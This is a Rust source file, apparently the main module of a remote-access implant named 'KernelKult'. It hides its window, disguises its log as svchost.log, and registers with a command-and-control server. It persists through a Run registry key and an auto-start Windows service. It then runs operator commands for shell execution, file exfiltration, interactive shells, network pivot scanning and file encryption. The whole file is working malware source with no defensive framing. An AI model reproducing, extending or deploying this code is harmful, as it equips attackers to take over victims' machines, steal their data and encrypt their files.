#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

mod config;
mod crypto;
mod comms;
mod executor;

use comms::C2Client;
use rand::Rng;
use std::thread;
use std::time::Duration;
use log::{info, error, warn};
use simplelog::*;
use std::fs::File;

#[cfg(windows)]
use windows_service::{
    define_windows_service,
    service::{
        ServiceControl, ServiceStatus, ServiceType,
    },
    service_control_handler::{self, ServiceControlHandlerResult, ServiceStatusHandle},
    service_dispatcher,
};

#[cfg(windows)]
define_windows_service!(ffi_service_main, windows_service_main);

fn main() {
    // Initialize stealthy logging
    let log_path = if cfg!(target_os = "windows") {
        "C:\\Windows\\Temp\\svchost.log"
    } else {
        "agent_debug.log"
    };

    if let Ok(file) = File::create(log_path) {
        let _ = WriteLogger::init(LevelFilter::Info, Config::default(), file);
    }

    info!("--- Agent Started (Ghost Mode) ---");

    #[cfg(windows)]
    {
        let args: Vec<String> = std::env::args().collect();
        if args.len() > 1 {
            match args[1].as_str() {
                "--install" => {
                    install_service();
                    return;
                }
                "--uninstall" => {
                    uninstall_service();
                    return;
                }
                _ => {}
            }
        }

        // Try to start as a service, if it fails, run as a normal process
        if let Err(_e) = service_dispatcher::start("KernelKult", ffi_service_main) {
            run_agent();
        }
    }

    #[cfg(not(windows))]
    run_agent();
}

#[cfg(windows)]
fn windows_service_main(_arguments: Vec<std::ffi::OsString>) {
    let event_handler = move |control_event| -> ServiceControlHandlerResult {
        match control_event {
            ServiceControl::Stop => ServiceControlHandlerResult::NoError,
            ServiceControl::Interrogate => ServiceControlHandlerResult::NoError,
            _ => ServiceControlHandlerResult::NotImplemented,
        }
    };

    let status_handle = service_control_handler::register("KernelKult", event_handler).unwrap();

    status_handle.set_service_status(ServiceStatus {
        service_type: ServiceType::OWN_PROCESS,
        current_state: windows_service::service::ServiceState::Running,
        controls_accepted: windows_service::service::ServiceControlAccept::STOP,
        exit_code: windows_service::service::ServiceExitCode::Win32(0),
        checkpoint: 0,
        wait_hint: Duration::default(),
        process_id: None,
    }).unwrap();

    run_agent();

    status_handle.set_service_status(ServiceStatus {
        service_type: ServiceType::OWN_PROCESS,
        current_state: windows_service::service::ServiceState::Stopped,
        controls_accepted: windows_service::service::ServiceControlAccept::empty(),
        exit_code: windows_service::service::ServiceExitCode::Win32(0),
        checkpoint: 0,
        wait_hint: Duration::default(),
        process_id: None,
    }).unwrap();
}

fn run_agent() {
    // Gather system information
    let os_name = std::env::consts::OS.to_string();
    let host = hostname::get()
        .map(|h| h.to_string_lossy().to_string())
        .unwrap_or_else(|_| "unknown".to_string());

    // Generate unique agent ID
    let agent_id = format!(
        "KK-{}-{:04X}",
        host.chars()
            .filter(|c| c.is_alphanumeric())
            .take(8)
            .collect::<String>()
            .to_uppercase(),
        rand::thread_rng().gen::<u16>()
    );

    info!("Agent ID: {}, OS: {}, Host: {}", agent_id, os_name, host);

    let mut c2_url = config::C2_URL.to_string();
    if c2_url.contains("{{") {
        warn!("C2_URL placeholder not replaced. Falling back to localhost.");
        c2_url = "http://localhost:9000".to_string();
    }

    let client = C2Client::with_url(&c2_url);

    // Registration loop
    loop {
        match client.register(&agent_id, &os_name, &host) {
            Ok(resp) => {
                info!("[+] Registered with C2: {} (status: {})", resp.agent_id, resp.status);
                establish_persistence();
                break;
            }
            Err(e) => {
                warn!("[!] Registration failed: {}. Retrying in 30s...", e);
                thread::sleep(Duration::from_secs(30));
            }
        }
    }

    // Derive encryption key
    let enc_key = if config::ENCRYPTION_KEY.starts_with("{{") {
        [0x00u8; 32]
    } else {
        crypto::hex_to_key(config::ENCRYPTION_KEY).unwrap_or([0x00u8; 32])
    };

    // Main check-in loop
    loop {
        let jitter = rand::thread_rng().gen_range(config::CHECKIN_MIN_SECS..=config::CHECKIN_MAX_SECS);

        match client.checkin(&agent_id) {
            Ok(commands) => {
                for cmd in commands {
                    match cmd.cmd_type.as_str() {
                        "exec" => {
                            let output = executor::exec_command(&cmd.args);
                            let _ = client.shell_put_output(&agent_id, &output);
                        }
                        "exfil" => {
                            executor::exfil_file(&client, &agent_id, &cmd.args);
                        }
                        "shell" => {
                            executor::shell_session(&client, &agent_id, &enc_key);
                        }
                        "pivot_scan" => {
                            let results = executor::pivot_scan(&cmd.args);
                            let output = results.join("\n");
                            let _ = client.shell_put_output(&agent_id, &format!("[PIVOT RESULTS]\n{}\n", output));
                        }
                        "crypt" => {
                            executor::ex_crypt_file(&client, &agent_id, &cmd.args, &enc_key);
                        }
                        _ => {
                            warn!("[?] Unknown command type: {}", cmd.cmd_type);
                        }
                    }
                }
            }
            Err(e) => {
                error!("[!] Checkin failed: {}", e);
            }
        }

        thread::sleep(Duration::from_secs(jitter));
    }
}

fn establish_persistence() {
    if cfg!(target_os = "windows") {
        if let Ok(exe_path) = std::env::current_exe() {
            let path_str = exe_path.to_string_lossy();
            let _ = std::process::Command::new("reg")
                .args(&[
                    "add",
                    "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                    "/v",
                    "KernelKult",
                    "/t",
                    "REG_SZ",
                    "/d",
                    &path_str,
                    "/f",
                ])
                .output();
        }
    }
}

#[cfg(windows)]
fn install_service() {
    if let Ok(exe_path) = std::env::current_exe() {
        let path_str = exe_path.to_string_lossy();
        // sc create KernelKult binPath= "..." start= auto
        let _ = std::process::Command::new("sc")
            .args(&[
                "create",
                "KernelKult",
                "binPath=",
                &path_str,
                "start=",
                "auto",
                "displayName=",
                "KernelKult Core Service"
            ])
            .output();
        info!("Service install attempted.");
    }
}

#[cfg(windows)]
fn uninstall_service() {
    let _ = std::process::Command::new("sc")
        .args(&["delete", "KernelKult"])
        .output();
    info!("Service uninstall attempted.");
}
